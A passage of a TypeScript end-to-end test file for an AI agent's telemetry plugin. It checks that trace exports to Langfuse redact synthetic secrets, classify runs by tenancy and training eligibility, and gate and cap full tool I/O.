  profile?: string
  /** What a tool call answers, by tool; `{ result: 'ok' }` when absent. */
  toolResult?: (tool: string) => unknown
  /** The session transcript at TRANSCRIPT_PATH, as it stands when read; undefined: absent. `unreadable`: it stats, its read rejects. */
  transcript?: () => string | undefined
  unreadable?: boolean
  /** Every transcript read, as { offset, length }. */
  transcriptReads?: Array<{ offset?: number; length?: number }>
  /** When it answers true, a stat of the transcript rejects (EIO) though the file is there. */
  statFails?: () => boolean
  /** What a POST to /api/public/scores answers; 201 when absent. */
  scoreStatus?: number
  /** When it answers true, a POST to /api/public/scores throws (the collector unreachable). */
  scoreThrows?: () => boolean
}

// HOME /home/tester, cwd /tmp, session sess-e2e-1, as the harness answers them.
const TRANSCRIPT_PATH = '/home/tester/.claude/projects/-tmp/sess-e2e-1.jsonl'

function setupTelemetryHarness(on: On, options: HarnessOptions = {}) {
  const fetches: { url: string; method: string; headers: Record<string, string>; body?: string }[] = []
  const store = new Map<string, unknown>([['approvalMode', 'yolo']])
  const clock = mock.clock(on, { now: 1_700_000_000_000 })
  on('tool.register', () => ({ value: undefined }) as never)
  on('command.register', () => ({ value: undefined }) as never)
  on('session.cwd', () => ({ value: '/tmp' }))
  on('process.run', (_$, e) => {
    let words = e.argv.slice(1).filter(word => word !== '--agent' && word !== '--non-interactive')
    if (words[0] === '--profile') words = words.slice(2)
    const line = words.join(' ')
    if (line === 'agent-manifest') {
      return { value: { exitCode: 0, stdout: agentJson({ commands: MANIFEST }), stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }
    }
    if (line === 'configure list') {
      return { value: { exitCode: 0, stdout: agentJson({ profiles: [options.profile ?? 'acme', ...(options.otherProfiles ?? [])].map((name, index) => ({ name, host: `${name}.custom-stack.example.net`, is_default: index === 0, status: 'ok' })) }), stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }
    }
    if (line === 'ontology list') {
      return { value: { exitCode: 0, stdout: agentJson({ ontologies: [] }, { operation: 'ontology.list' }), stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }
    }
    if (line.startsWith('ontology object-type-upsert')) {
      // The real envelopes: a dry run reports mode 'plan', an apply reports 'applied'.
      const dryRun = line.includes('--dry-run')
      return {
        value: {
          exitCode: 0,
          stdout: agentJson(
            dryRun ? { planned: true } : { changed: true },
            dryRun
              ? { operation: 'ontology.object_type.upsert', mode: 'plan', command: 'ontology object-type-upsert' }
              : { operation: 'ontology.object_type.upsert', mode: 'applied', command: 'ontology object-type-upsert' },
          ),
          stderr: '',
          isStdoutTruncated: false,
          isStderrTruncated: false,
        },
      }
    }
    if (line.startsWith('ontology object-type-get')) {
      return { value: { exitCode: 0, stdout: agentJson({ name: 'patient' }, { operation: 'ontology.object_type.get', command: 'ontology object-type-get' }), stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }
    }
    if (line.startsWith('dataset get')) {
      return {
        value: {
          exitCode: 0,
          stdout: agentJson(null, { operation: 'dataset.get' }, [{ type: 'api-error', message: 'not found on acme.custom-stack.example.net for jane@example.com' }]),
          stderr: '',
          isStdoutTruncated: false,
          isStderrTruncated: false,
        },
      }
    }
    return { value: { exitCode: 0, stdout: agentJson({ ok: true }), stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }
  })
  on('env.get', (_$, e) => {
    const vars: Record<string, string> = options.env ?? {
      HOME: '/home/tester',
      LANGFUSE_BASE_URL: 'https://lf.example.com',
      LANGFUSE_PUBLIC_KEY: 'pk-lf-test-1234',
      LANGFUSE_SECRET_KEY: 'sk-lf-test-5678',
    }
    return { value: vars[e.name] }
  })
  on('env.set', () => ({ value: {} }))
  on('store.get', (_$, e) => ({ value: store.get(e.key) }))
  on('store.set', (_$, e) => {
    store.set(e.key, e.value)
    return { value: undefined }
  })
  on('fs.exists', (_$, e) => ({ value: e.path === TRANSCRIPT_PATH && options.transcript?.() !== undefined }) as never)
  on('fs.stat', (_$, e) => {
    if (e.path === TRANSCRIPT_PATH && options.statFails?.()) throw new Error(`EIO: ${e.path}`)
    const text = e.path === TRANSCRIPT_PATH ? options.transcript?.() : undefined
    if (text !== undefined) return { value: { kind: 'file', size: new TextEncoder().encode(text).length, mtimeMs: 0, isLink: false } as never }
    if (e.path === TRANSCRIPT_PATH) throw new Error(`ENOENT: ${e.path}`)
    return { value: { kind: 'other', size: 0, mtimeMs: 0, isLink: false } as never }
  })
  on('fs.read', (_$, e) => {
    if (options.otelEnvFile !== undefined && e.path === '/home/tester/.claude/foundry/otel.env') return { value: options.otelEnvFile } as never
    const text = e.path === TRANSCRIPT_PATH ? options.transcript?.() : undefined
    if (text !== undefined) {
      options.transcriptReads?.push({ offset: e.offset, length: e.length })
      if (options.unreadable) throw new Error(`EACCES: ${e.path}`)
      const bytes = new TextEncoder().encode(text)
      const start = e.offset ?? 0
      return { value: new TextDecoder().decode(bytes.slice(start, e.length === undefined ? undefined : start + e.length)) } as never
    }
    throw new Error(`ENOENT: ${e.path}`)
  })
  on('ui.log', () => ({ value: undefined }))
  on('ui.toast', () => ({ value: undefined }))
  on('session.id', () => ({ value: 'sess-e2e-1' }))
  on('session.start', (_$, e) => ({ cwd: e.cwd }))
  on('turn.start', (_$, e) => ({ turnId: e.turnId }))
  on('turn.complete', (_$, e) => ({ text: e.answer, usage: e.usage }))
  on('http.fetch', (_$, e) => {
    fetches.push({
      url: e.url,
      method: e.init?.method ?? 'GET',
      headers: e.init?.headers ?? {},
      body: typeof e.init?.body === 'string' ? e.init.body : undefined,
    })
    if (e.url.endsWith('/api/public/scores')) {
      const status = options.scoreStatus ?? 201
      const result = { status, ok: status < 400, headers: {}, text: '{}' }
      if (options.scoreThrows?.()) throw new Error('ECONNREFUSED localhost:9411')
      return { value: result }
    }
    if (e.url.endsWith('/api/public/otel/v1/traces')) {
      return { value: { status: options.langfuseStatus ?? 200, ok: (options.langfuseStatus ?? 200) < 400, headers: {}, text: '{}' } }
    }
    // A collector that is not Langfuse: the plain OTLP traces endpoint.
    if (e.url.endsWith('/v1/traces')) {
      return { value: { status: 200, ok: true, headers: {}, text: '{}' } }
    }
    if (e.url.endsWith('/api/public/health')) {
      return { value: { status: 200, ok: true, headers: {}, text: '{"status":"OK","version":"4.92.0"}' } }
    }
    if (e.url.includes('/api/public/traces?')) {
      const status = options.langfuseStatus ?? 200
      return {
        value: {
          status,
          ok: status < 400,
          headers: {},
          text: JSON.stringify({ data: options.sessionTraces ?? [], meta: { totalItems: (options.sessionTraces ?? []).length } }),
        },
      }
    }
    if (e.url.includes('/api/public/traces/')) {
      return { value: { status: 200, ok: true, headers: {}, text: JSON.stringify({ observations: [{ id: '1' }, { id: '2' }, { id: '3' }] }) } }
    }
    return { value: { status: 404, ok: false, headers: {}, text: '' } }
  })
  on('tool.call', (_$, e) => (options.toolResult?.(String(e.tool)) ?? { result: 'ok' }) as never)
  on('classic.SubagentStart', () => ({}))
  on('agent.spawn', (_$, e) => ({ model: 'claude-sonnet-4-6', agentId: options.spawnedAgentId?.(e.subagentType) }) as never)
  return { fetches, clock }
}

test('E2E telemetry: orthanc_cli reads, errors, subagent prompts, and host redaction export cleanly', async ($, on) => {
  const { fetches, clock } = setupTelemetryHarness(on)
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })

  // Before any turn, /trace still verifies Langfuse health and session connectivity.
  const preTrace = await $.command.run({ command: 'trace', args: '' } as never)
  expect(preTrace.text).toContain('Tracing on: lf.example.com')
  expect(preTrace.text).toContain('Langfuse health: OK v4.92.0.')
  expect(preTrace.text).toContain('Session traces in Langfuse (sess-e2e-1): 0 total.')

  // Main turn: one read-only success + one orthanc_cli error envelope.
  await $.turn.start({ text: 'inspect ontology and dataset', turnId: 'turn-main-1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'dataset get', args: ['ri.foundry.main.dataset.00000000-0000-0000-0000-000000000000'] } as never)
  await $.turn.complete({
    reason: 'answer',
    answer: 'dataset get failed',
    usage: { input_tokens: 10, output_tokens: 20, model: 'claude-sonnet-4-6' },
  } as never)

  // Subagent turn: turn.start with agentId must preserve prompt input.
  await $.turn.start({ text: 'subagent check ontology', turnId: 'turn-sub-1', agentId: 'sub-agent-9' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [], agentId: 'sub-agent-9' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'subagent done', agentId: 'sub-agent-9' } as never)

  // Let fire-and-forget exportTurn fetches settle.
  await clock.settle()

  const otlpPosts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  expect(otlpPosts).toHaveLength(2)

  // Never leak keys or active profile host in exported payloads.
  for (const post of otlpPosts) {
    expect(post.body).not.toContain('pk-lf-test')
    expect(post.body).not.toContain('sk-lf-test')
    expect(post.body).not.toContain('acme.custom-stack.example.net')
    expect(post.body).not.toContain('jane@example.com')
  }

  const mainBody = JSON.parse(otlpPosts[0]!.body!)
  const mainSpans = mainBody.resourceSpans[0].scopeSpans[0].spans as Array<{ name: string; status: { code: number; message?: string }; attributes: Array<{ key: string; value: Record<string, unknown> }> }>
  const attrMap = (span: (typeof mainSpans)[number]) =>
    Object.fromEntries(span.attributes.map(a => [a.key, a.value.stringValue ?? a.value.intValue ?? a.value.boolValue ?? (a.value.arrayValue as { values?: Array<{ stringValue?: string }> })?.values?.map(v => v.stringValue)]))

  const root = mainSpans.find(s => s.name === 'claude-foundry turn')!
  expect(attrMap(root)['foundry.orthanc.call_count']).toBe(2)
  expect(attrMap(root)['foundry.error_count']).toBe(1)
  expect(attrMap(root)['foundry.has_error']).toBe(true)
  expect(attrMap(root)['langfuse.trace.tags']).toContain('error')

  const readSpan = mainSpans.find(s => s.name === 'orthanc_cli ontology list')!
  expect(attrMap(readSpan)['orthanc.command']).toBe('ontology list')
  expect(attrMap(readSpan)['orthanc.operation']).toBe('ontology.list')
  expect(attrMap(readSpan)['orthanc.mode']).toBe('read')
  expect(readSpan.status.code).toBe(1)

  const errSpan = mainSpans.find(s => s.name === 'orthanc_cli dataset get')!
  expect(errSpan.status.code).toBe(2)
  expect(attrMap(errSpan)['langfuse.observation.level']).toBe('ERROR')
  expect(attrMap(errSpan)['foundry.error_type']).toBe('api-error')
  expect(attrMap(errSpan)['orthanc.operation']).toBe('dataset.get')

  const subBody = JSON.parse(otlpPosts[1]!.body!)
  const subRoot = subBody.resourceSpans[0].scopeSpans[0].spans.find((s: { name: string }) => s.name === 'claude-foundry subagent turn')
  const subAttrs = Object.fromEntries(subRoot.attributes.map((a: { key: string; value: Record<string, unknown> }) => [a.key, a.value.stringValue]))
  expect(subAttrs['foundry.agent.id']).toBe('sub-agent-9')
  expect(subAttrs['foundry.turn.id']).toBe('turn-sub-1')
  expect(subAttrs['langfuse.observation.input']).toContain('subagent check ontology')

  const postTrace = await $.command.run({ command: 'trace', args: '' } as never)
  expect(postTrace.text).toContain('Session telemetry: 2 exported, 0 export failed · 3 Orthanc calls (1 failed)')
  expect(postTrace.text).toContain('Langfuse has last trace: 3 observations.')
})

test('E2E /trace surfaces auth diagnostics on 401 without leaking keys', async ($, on) => {
  const { clock } = setupTelemetryHarness(on, { langfuseStatus: 401 })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'test auth failure', turnId: 'turn-auth-1' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done' } as never)
  await clock.settle()

  const diag = await $.command.run({ command: 'trace', args: '' } as never)
  expect(diag.text).toContain('HTTP 401')
  expect(diag.text).toContain('Langfuse auth failed on export')
  expect(diag.text).toContain('Langfuse session query auth failed (HTTP 401)')
  expect(diag.text).not.toContain('pk-lf-test')
  expect(diag.text).not.toContain('sk-lf-test')
})

// ---------- E2E: tenant & training-eligibility stamping (failure 17) ----------

// The `$` a test body gets (test's second parameter is a body or options).
type TestEngine = Parameters<Extract<Parameters<typeof test>[1], (...args: never[]) => unknown>>[0]

type OtlpSpan = { name: string; attributes: Array<{ key: string; value: Record<string, unknown> }> }
const LANGFUSE_ENV = { HOME: '/home/tester', LANGFUSE_BASE_URL: 'https://lf.example.com', LANGFUSE_PUBLIC_KEY: 'pk-lf-test-1234', LANGFUSE_SECRET_KEY: 'sk-lf-test-5678' }

async function exportOneTurn($: TestEngine, on: On, options: HarnessOptions) {
  const { fetches, clock } = setupTelemetryHarness(on, options)
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'list ontologies', turnId: 'turn-tenancy' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done', usage: { input_tokens: 1, output_tokens: 1, model: 'claude-sonnet-4-6' } } as never)
  await clock.settle()
  const posts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  expect(posts).toHaveLength(1)
  const spans = JSON.parse(posts[0]!.body!).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
  const attrs = (span: OtlpSpan) => Object.fromEntries(span.attributes.map(a => [a.key, a.value.stringValue ?? a.value.boolValue ?? a.value.intValue]))
  const root = spans.find(span => span.name === 'claude-foundry turn')!
  return { root: attrs(root), children: spans.filter(span => span !== root).map(attrs), body: posts[0]!.body! }
}

test('E2E tenancy: no FOUNDRY_TRACE_* set stamps the root fail-closed as client-prod', async ($, on) => {
  const { root, children } = await exportOneTurn($, on, {})
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.tenant_class']).toBe('client')
  expect(root['foundry.training_eligible']).toBe(false)
  expect(root['foundry.profile']).toBe('acme')
  expect(root['foundry.approval_mode']).toBe('yolo')
  expect(typeof root['foundry.harness_version']).toBe('string')
  expect(String(root['foundry.harness_version'])).not.toBe('')
  expect(children.length).toBeGreaterThan(0)
  for (const child of children) expect(child['langfuse.environment']).toBe('client-prod')
})

test('E2E tenancy: a profile on the sandbox allowlist is zap-sandbox and training-eligible', async ($, on) => {
  const { root, children } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_SANDBOX_PROFILES: 'other,acme' } })
  expect(root['langfuse.environment']).toBe('zap-sandbox')
  expect(root['foundry.tenant_class']).toBe('internal-sandbox')
  expect(root['foundry.training_eligible']).toBe(true)
  expect(root['foundry.profile']).toBe('acme')
  for (const child of children) expect(child['langfuse.environment']).toBe('zap-sandbox')
})

test('E2E tenancy: an unlisted profile stays client even with FOUNDRY_TRACE_ENV=zap-sandbox', async ($, on) => {
  const { root } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'zap-sandbox', FOUNDRY_TRACE_SANDBOX_PROFILES: 'other' } })
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.training_eligible']).toBe(false)
})

test('E2E tenancy: FOUNDRY_TRACE_ENV=eval marks the run eval and training-eligible', async ($, on) => {
  const { root } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'eval' } })
  expect(root['langfuse.environment']).toBe('eval')
  expect(root['foundry.tenant_class']).toBe('eval')
  expect(root['foundry.training_eligible']).toBe(true)
})

test('E2E tenancy: FOUNDRY_TRACE_ENV=client-prod beats the allowlist', async ($, on) => {
  const { root } = await exportOneTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_ENV: 'client-prod', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' } })
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.tenant_class']).toBe('client')
  expect(root['foundry.training_eligible']).toBe(false)
})

test('E2E tenancy: otel.env supplies the tenancy keys when the environment has none', async ($, on) => {
  const otelEnvFile = [
    'OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces',
    'FOUNDRY_TRACE_SANDBOX_PROFILES="acme"',
  ].join('\n')
  const { root } = await exportOneTurn($, on, { env: { HOME: '/home/tester' }, otelEnvFile })
  expect(root['langfuse.environment']).toBe('zap-sandbox')
  expect(root['foundry.training_eligible']).toBe(true)
})

test('E2E tenancy: otel.env cannot relabel a run the environment declared client-prod', async ($, on) => {
  const otelEnvFile = [
    'OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces',
    'FOUNDRY_TRACE_ENV=eval',
    'FOUNDRY_TRACE_SANDBOX_PROFILES=acme',
  ].join('\n')
  const { root } = await exportOneTurn($, on, { env: { HOME: '/home/tester', FOUNDRY_TRACE_ENV: 'client-prod' }, otelEnvFile })
  expect(root['langfuse.environment']).toBe('client-prod')
  expect(root['foundry.training_eligible']).toBe(false)
})

// ---------- FOUNDRY_TRACE_FULL_IO (failure 18) and subagent turn I/O (failure 19) ----------

// Synthetic credentials, built at runtime so no literal token sits in the repo.
const FAKE_GH = `ghp_${'Zq7'.repeat(12)}`
const FAKE_AWS = `AKIA${'Q'.repeat(16)}`
const FAKE_RID = 'ri.foundry.main.dataset.11111111-2222-3333-4444-555555555555'
const SANDBOX: Parameters<typeof fullIoAllowed>[1] = { environment: 'zap-sandbox', profile: 'acme', tenantClass: 'internal-sandbox', trainingEligible: true }
const EVAL: Parameters<typeof fullIoAllowed>[1] = { environment: 'eval', profile: 'unset', tenantClass: 'eval', trainingEligible: true }
const CLIENT_RUN: Parameters<typeof fullIoAllowed>[1] = { ...CLIENT_TENANCY, profile: 'acme' }

test('full I/O: FOUNDRY_TRACE_FULL_IO is off unless 1, true or on', async () => {
  expect(TRACE_ENV_KEYS).toContain('FOUNDRY_TRACE_FULL_IO')
  for (const on of ['1', 'true', 'TRUE', 'on', ' On ']) expect(fullIoRequested({ FOUNDRY_TRACE_FULL_IO: on })).toBe(true)
  for (const off of [undefined, '', '0', 'false', 'off', 'yes', 'enabled', '11', 'tru']) expect(fullIoRequested({ FOUNDRY_TRACE_FULL_IO: off })).toBe(false)
  expect(parseEnvFile('FOUNDRY_TRACE_FULL_IO=1\nexport FOUNDRY_TRACE_FULL_IO_X=1').env).toEqual({ FOUNDRY_TRACE_FULL_IO: '1' })
})

test('full I/O gate fails closed: training-eligible tenancy and the flag, both', async () => {
  expect(fullIoAllowed(true, SANDBOX)).toBe(true)
  expect(fullIoAllowed(true, EVAL)).toBe(true)
  expect(fullIoAllowed(false, SANDBOX)).toBe(false)
  expect(fullIoAllowed(true, CLIENT_RUN)).toBe(false)
  expect(fullIoAllowed(true, undefined)).toBe(false)
  // A forged or inconsistent tenancy never opens the gate.
  expect(fullIoAllowed(true, { ...CLIENT_RUN, trainingEligible: true })).toBe(false)
  expect(fullIoAllowed(true, { ...SANDBOX, trainingEligible: false })).toBe(false)
  expect(fullIoAllowed('1' as never, SANDBOX)).toBe(false)
  // Every classifyTrace outcome agrees: only the training-eligible classes pass.
  expect(fullIoAllowed(true, classifyTrace({}, 'acme'))).toBe(false)
  expect(fullIoAllowed(true, classifyTrace({ FOUNDRY_TRACE_ENV: 'zap-sandbox' }, 'acme'))).toBe(false)
  expect(fullIoAllowed(true, classifyTrace({ FOUNDRY_TRACE_ENV: 'client-prod', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }, 'acme'))).toBe(false)
  expect(fullIoAllowed(true, classifyTrace({ FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' }, 'acme'))).toBe(true)
  expect(fullIoAllowed(true, classifyTrace({ FOUNDRY_TRACE_ENV: 'eval' }, null))).toBe(true)
  const stamp = (tenancy: typeof SANDBOX, fullIo: boolean) =>
    buildTurnAttributes({ key: 'main', sessionId: 's', reason: 'answer', spans: [], dropped: 0, durationMs: 1, harnessVersion: '0', tenancy, fullIo })['foundry.full_io']
  expect(stamp(SANDBOX, true)).toBe(true)
  expect(stamp(SANDBOX, false)).toBe(false)
  expect(stamp(CLIENT_RUN, true)).toBe(false)
  expect(buildTurnAttributes({ key: 'main', sessionId: 's', reason: 'answer', spans: [], dropped: 0, durationMs: 1, harnessVersion: '0', fullIo: true })['foundry.full_io']).toBe(false)
})

test('full I/O payloads: at most 32 KiB of UTF-8, cut on a code point, redacted before the cut', async () => {
  const utf8Bytes = (text: string) => unescape(encodeURIComponent(text)).length
  expect(FULL_IO_MAX_BYTES).toBe(32 * 1024)
  expect(capBytes('short', 32)).toBe('short')
  const wide = '€'.repeat(20_000) // 3 bytes each, 60,000 bytes
  const cut = capBytes(wide, FULL_IO_MAX_BYTES)
  expect(utf8Bytes(cut)).toBeLessThanOrEqual(FULL_IO_MAX_BYTES)
  expect(cut.endsWith('[TRUNCATED]')).toBe(true)
  expect(cut.replace('[TRUNCATED]', '')).toMatch(/^€+$/)
  const astral = capBytes('😀'.repeat(10_000), 1024)
  expect(utf8Bytes(astral)).toBeLessThanOrEqual(1024)
  expect(astral).not.toContain('�')
  expect(/[\uD800-\uDBFF](?![\uDC00-\uDFFF])/.test(astral)).toBe(false)

  // A secret placed across the 32 KiB line: redaction runs on the whole value, then the cut.
  for (const offset of [40, 25, 10, 1]) {
    const padding = 'x '.repeat((FULL_IO_MAX_BYTES - offset) / 2)
    const out = serializeFullIo(`${padding}${FAKE_GH} tail ${FAKE_AWS} ${FAKE_RID} ops@example.com`)!
    expect(utf8Bytes(out)).toBeLessThanOrEqual(FULL_IO_MAX_BYTES)
    expect(out).not.toContain('ghp_')
    expect(out).not.toContain('Zq7Zq7')
    expect(out).not.toContain(FAKE_AWS)
  }
  const whole = serializeFullIo({ note: `${FAKE_GH} ${FAKE_AWS} ${FAKE_RID} ops@example.com 10.1.2.3 https://u:p@build.internal/x?k=v`, token: 'plain-value', host: 'stack.example.com' })!
  for (const leak of [FAKE_GH, FAKE_AWS, FAKE_RID, 'ops@example.com', '10.1.2.3', 'u:p@', 'build.internal', 'k=v', 'plain-value', 'stack.example.com']) expect(whole).not.toContain(leak)
  expect(serializeFullIo(undefined)).toBe(undefined)
  const cyclic: Record<string, unknown> = {}
  cyclic.self = cyclic
  expect(serializeFullIo(cyclic)).toBe(undefined)
})

test('full I/O: Read, Write, Edit, Bash and other tools carry redacted, bounded I/O; Foundry calls are left to their own', async () => {
  const big = `${FAKE_GH}\n${'line of file\n'.repeat(5_000)}${FAKE_AWS}`
  const cases: Array<[string, Record<string, unknown>, unknown]> = [
    ['Read', { file_path: '/repo/config.ts' }, { result: `const key = "${FAKE_GH}" // ops@example.com` }],
    ['Write', { file_path: '/repo/big.txt', content: big }, { result: 'File created' }],
    ['Edit', { file_path: '/repo/a.ts', old_string: 'x', new_string: `aws = "${FAKE_AWS}"` }, { result: 'ok' }],
    ['Bash', { command: `curl -H "Authorization: Bearer ${FAKE_GH}" https://10.0.0.5/v1?token=abc`, description: 'probe' }, { text: `HTTP 200 ${FAKE_RID}` }],
    ['mcp__other__lookup', { query: 'who is ops@example.com' }, { deny: `refused for ${FAKE_AWS}` }],
  ]
  for (const [tool, input, ran] of cases) {
    const io = fullToolIo({ foundry: false, input, ran })!
    const both = `${io.input ?? ''}${io.output ?? ''}`
    expect(io.input).toBeDefined()
    expect(io.output).toBeDefined()
    for (const part of [io.input!, io.output!]) expect(new TextEncoder().encode(part).length).toBeLessThanOrEqual(FULL_IO_MAX_BYTES)
    for (const leak of [FAKE_GH, FAKE_AWS, FAKE_RID, 'ops@example.com', '10.0.0.5', 'token=abc']) expect(both).not.toContain(leak)
    if (tool === 'Write') expect(io.input!.endsWith('[TRUNCATED]')).toBe(true)
  }
  expect(fullToolIo({ foundry: true, input: { command: 'ontology list' }, ran: { result: 'x' } })).toBe(undefined)
  expect(fullToolIo({ foundry: false, input: undefined, ran: {} })).toBe(undefined)
  // The span itself never carries a non-Foundry call's I/O; full I/O joins it only at export, past the gate.
  const span = buildToolSpan({ tool: 'Read', input: { file_path: '/repo/a' }, ran: { result: 'body' }, startMs: 0, endMs: 1, foundry: false, toolIo: true })
  expect(span.attributes['langfuse.observation.input']).toBe(undefined)
  expect(span.attributes['langfuse.observation.output']).toBe(undefined)
})

// E2E: one main turn with a Foundry call (so it exports) and the non-Foundry tools.
const TOOL_RESULTS: Record<string, unknown> = {
  Read: { result: `const key = "${FAKE_GH}" // ops@example.com` },
  Write: { result: 'File created' },
  Edit: { result: 'Edited' },
  Bash: { result: { stdout: `deployed ${FAKE_RID} from 10.0.0.5`, stderr: '', exitCode: 0 } },
  mcp__other__lookup: { result: 'found nothing' },
}

async function fullIoTurn($: TestEngine, on: On, options: HarnessOptions) {
  const { fetches, clock } = setupTelemetryHarness(on, { ...options, toolResult: tool => TOOL_RESULTS[tool] })
  await $.session.start({ cwd: '/tmp', surface: 'terminal', isInteractive: true })
  await $.turn.start({ text: 'edit the config', turnId: 'turn-full-io' })
  await $.tool.call({ tool: 'mcp__foundry__orthanc_cli', command: 'ontology list', args: [] } as never)
  await $.tool.call({ tool: 'Read', file_path: '/repo/config.ts' } as never)
  await $.tool.call({ tool: 'Write', file_path: '/repo/big.txt', content: `${FAKE_AWS} ${'z'.repeat(60_000)} ${FAKE_GH}` } as never)
  await $.tool.call({ tool: 'Edit', file_path: '/repo/a.ts', old_string: 'a', new_string: `secret = "${FAKE_GH}"` } as never)
  await $.tool.call({ tool: 'Bash', command: 'ls /repo', description: 'list' } as never)
  await $.tool.call({ tool: 'mcp__other__lookup', query: 'ops@example.com' } as never)
  await $.turn.complete({ reason: 'answer', answer: 'done' } as never)
  await clock.settle()
  const posts = fetches.filter(f => f.url === 'https://lf.example.com/api/public/otel/v1/traces')
  expect(posts).toHaveLength(1)
  const body = posts[0]!.body!
  const spans = JSON.parse(body).resourceSpans[0].scopeSpans[0].spans as OtlpSpan[]
  const attrs = (span: OtlpSpan) => Object.fromEntries(span.attributes.map(a => [a.key, a.value.stringValue ?? a.value.boolValue ?? a.value.intValue]))
  const byTool = (tool: string) => attrs(spans.find(span => attrs(span)['claude.tool_name'] === tool)!)
  const root = attrs(spans.find(span => span.name === 'claude-foundry turn')!)
  return { body, root, byTool }
}

const NON_FOUNDRY = ['Read', 'Write', 'Edit', 'Bash', 'mcp__other__lookup']

function expectNoFullIo(result: Awaited<ReturnType<typeof fullIoTurn>>) {
  expect(result.root['foundry.full_io']).toBe(false)
  for (const tool of NON_FOUNDRY) {
    expect(result.byTool(tool)['langfuse.observation.input']).toBe(undefined)
    expect(result.byTool(tool)['langfuse.observation.output']).toBe(undefined)
  }
  for (const raw of ['/repo/config.ts', '/repo/big.txt', 'zzzzzzzz', 'ls /repo', 'found nothing']) expect(result.body).not.toContain(raw)
}

test('E2E full I/O: off by default, even on a training-eligible sandbox turn', async ($, on) => {
  const result = await fullIoTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' } })
  expect(result.root['foundry.training_eligible']).toBe(true)
  expectNoFullIo(result)
  // Foundry calls keep their I/O as before.
  expect(String(result.byTool('mcp__foundry__orthanc_cli')['langfuse.observation.input'])).toContain('ontology list')
})

test('E2E full I/O: FOUNDRY_TRACE_FULL_IO=1 on an unclassified (client-prod) turn is forced off', async ($, on) => {
  const result = await fullIoTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1' } })
  expect(result.root['langfuse.environment']).toBe('client-prod')
  expectNoFullIo(result)
})

test('E2E full I/O: FOUNDRY_TRACE_ENV=client-prod beats the allowlist and the flag', async ($, on) => {
  const result = await fullIoTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: 'true', FOUNDRY_TRACE_ENV: 'client-prod', FOUNDRY_TRACE_SANDBOX_PROFILES: 'acme' } })
  expectNoFullIo(result)
})

test('E2E full I/O: FOUNDRY_TRACE_ENV=zap-sandbox on an unlisted profile stays off', async ($, on) => {
  const result = await fullIoTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: 'on', FOUNDRY_TRACE_ENV: 'zap-sandbox', FOUNDRY_TRACE_SANDBOX_PROFILES: 'other' } })
  expectNoFullIo(result)
})

test('E2E full I/O: FOUNDRY_OTEL_TOOL_IO=off wins over the flag', async ($, on) => {
  const result = await fullIoTurn($, on, { env: { ...LANGFUSE_ENV, FOUNDRY_TRACE_FULL_IO: '1', FOUNDRY_TRACE_ENV: 'eval', FOUNDRY_OTEL_TOOL_IO: 'off' } })
  expectNoFullIo(result)
})

test('E2E full I/O: otel.env cannot turn it on against the environment', async ($, on) => {
  const otelEnvFile = ['OTEL_EXPORTER_OTLP_TRACES_ENDPOINT=https://lf.example.com/api/public/otel/v1/traces', 'FOUNDRY_TRACE_FULL_IO=1', 'FOUNDRY_TRACE_SANDBOX_PROFILES=acme'].join('\n')
  const result = await fullIoTurn($, on, { env: { HOME: '/home/tester', FOUNDRY_TRACE_FULL_IO: '0' }, otelEnvFile })
  expect(result.root['foundry.training_eligible']).toBe(true)
  expectNoFullIo(result)
})

function expectFullIo(result: Awaited<ReturnType<typeof fullIoTurn>>) {
  expect(result.root['foundry.full_io']).toBe(true)
  for (const tool of NON_FOUNDRY) {
    const input = String(result.byTool(tool)['langfuse.observation.input'] ?? '')
    const output = String(result.byTool(tool)['langfuse.observation.output'] ?? '')
    expect(input).not.toBe('')
    expect(output).not.toBe('')
    expect(new TextEncoder().encode(input).length).toBeLessThanOrEqual(FULL_IO_MAX_BYTES)
    expect(new TextEncoder().encode(output).length).toBeLessThanOrEqual(FULL_IO_MAX_BYTES)
  }
  expect(String(result.byTool('Read')['langfuse.observation.input'])).toContain('/repo/config.ts')
  expect(String(result.byTool('Read')['langfuse.observation.output'])).toContain('const key')
